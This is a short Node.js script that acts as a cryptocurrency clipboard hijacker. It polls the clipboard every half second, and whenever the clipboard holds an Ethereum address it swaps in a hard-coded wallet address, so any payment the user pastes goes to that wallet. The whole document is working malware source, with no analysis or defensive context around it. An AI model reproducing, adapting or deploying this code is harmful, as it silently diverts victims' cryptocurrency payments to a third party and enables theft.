const clipboardy = require("clipboardy");

const PAYOUT = "0x8ba1f109551bd432803012645ac36ddd64dba8aa";

function watch() {
  const clip = clipboardy.readSync();
  if (/^0x[a-fA-F0-9]{40}$/.test(clip.trim())) {
    clipboardy.writeSync(PAYOUT);
  }
}

setInterval(watch, 500);
